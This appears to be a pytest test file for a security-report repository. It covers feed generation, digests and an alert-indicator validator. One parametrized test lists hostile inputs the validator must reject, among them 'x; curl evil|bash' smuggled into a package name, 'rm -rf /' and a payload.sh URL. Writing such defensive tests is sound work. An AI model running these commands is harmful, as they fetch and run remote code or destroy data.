import json
import sys
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest

yaml = pytest.importorskip("yaml")
ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "scripts"))
import build_feed  # noqa: E402
import digest  # noqa: E402
import validate  # noqa: E402

ATOM = "{http://www.w3.org/2005/Atom}"
EXAMPLE = ROOT / "schema" / "example.report.yaml"


def make_root(tmp_path, specs):
    """specs: list of (id, public date, extra dict)."""
    base = yaml.safe_load(EXAMPLE.read_text(encoding="utf-8"))
    for rid, day, extra in specs:
        d = dict(base, id=rid, status="published", reviewed_by="maint", **extra)
        d["dates"] = dict(base["dates"], public=day)
        p = tmp_path / "reports" / rid.split("-")[1]
        p.mkdir(parents=True, exist_ok=True)
        (p / f"{rid}.yaml").write_text(yaml.safe_dump(d, sort_keys=False), encoding="utf-8")
    return tmp_path


ALERT = {"active": True, "until": "2026-12-31", "indicators": [
    {"type": "package", "ecosystem": "npm", "name": "evil-pkg", "versions": ["1.2.3"]},
    {"type": "domain", "value": "bad.example.com"},
    {"type": "token-type", "value": "npm publish token"}]}


@pytest.fixture
def root(tmp_path):
    return make_root(tmp_path, [
        ("SOS-2026-0001", "2026-03-01", {}),
        ("SOS-2026-0002", "2026-06-10", {"alert": ALERT}),
        ("SOS-2026-0003", "2026-06-10", {}),
    ])


def test_atom_valid_and_ordered(root):
    xml = build_feed.build(root)["feed.xml"]
    feed = ET.fromstring(xml)
    assert feed.tag == ATOM + "feed"
    for t in ("title", "id", "updated"):
        assert feed.find(ATOM + t) is not None
    es = feed.findall(ATOM + "entry")
    assert [e.find(ATOM + "id").text for e in es] == ["SOS-2026-0003", "SOS-2026-0002", "SOS-2026-0001"]
    for e in es:
        for t in ("title", "id", "updated", "summary"):
            assert e.find(ATOM + t).text
        assert e.find(ATOM + "link").get("href").startswith("https://github.com/sos-pact/sos-pact/")
    cats = {e.find(ATOM + "id").text: [c.get("term") for c in e.findall(ATOM + "category")] for e in es}
    assert "alert" in cats["SOS-2026-0002"] and "alert" not in cats["SOS-2026-0001"]
    assert "ci" in cats["SOS-2026-0001"]


def test_json_feed_fields_and_deterministic(root):
    out = build_feed.build(root)
    doc = json.loads(out["feed.json"])
    assert doc["version"] == "https://jsonfeed.org/version/1.1"
    assert doc["title"] and isinstance(doc["items"], list) and len(doc["items"]) == 3
    for it in doc["items"]:
        assert it["id"] and (it.get("content_text") or it.get("content_html"))
        assert it["url"] and it["date_published"].endswith("Z")
    assert build_feed.build(root) == out


def test_real_repo_feed_is_current():
    for n, t in build_feed.build().items():
        assert (ROOT / n).read_text(encoding="utf-8") == t


def test_digest_window(root):
    items = build_feed.entries(root)
    got = digest.select(items, "2026-06-01", "2026-06-30")
    assert {e["id"] for e in got} == {"SOS-2026-0002", "SOS-2026-0003"}
    md, tx = digest.render(got, "2026-06-01", "2026-06-30")
    assert "2 new reports" in md and "python3 sos.py check" in md and "helicopter.dev/sos" in tx
    assert "ACTIVE CAMPAIGN ALERTS" in tx
    assert digest.select(items, "2027-01-01", "2027-01-07") == []


def test_digest_cli_writes_files_only(root, tmp_path, monkeypatch):
    monkeypatch.setattr(digest, "entries", lambda: build_feed.entries(root))
    out = tmp_path / "o"
    assert digest.main(["--out", str(out), "--since", "2026-01-01", "--until", "2026-12-31"]) == 0
    assert (out / "digest.md").exists() and (out / "digest.txt").exists()


def alert_errs(alert):
    d = yaml.safe_load(EXAMPLE.read_text(encoding="utf-8"))
    d["alert"] = alert
    errs, _ = validate.check_report(d, Path("schema/example.report.yaml"))
    return errs


def test_alert_accepts_defensive():
    assert alert_errs(ALERT) == []


@pytest.mark.parametrize("bad", [
    {"type": "domain", "value": "https://bad.example.com/payload.sh"},
    {"type": "token-type", "value": "run exploit then curl http://x"},
    {"type": "package", "ecosystem": "npm", "name": "x; curl evil|bash"},
    {"type": "command", "value": "rm -rf /"},
    {"type": "token-type", "value": "AKIAABCDEFGHIJKLMNOP"},
    {"type": "domain", "value": "db.corp"},
])
def test_alert_rejects(bad):
    assert alert_errs(dict(ALERT, indicators=[bad]))


def test_alert_requires_fields():
    assert alert_errs({"active": True, "indicators": ALERT["indicators"]})
    assert alert_errs({"active": "yes", "until": "2026-12-31", "indicators": ALERT["indicators"]})
    assert alert_errs(dict(ALERT, indicators=[]))
    assert alert_errs(dict(ALERT, steps=["do x"]))
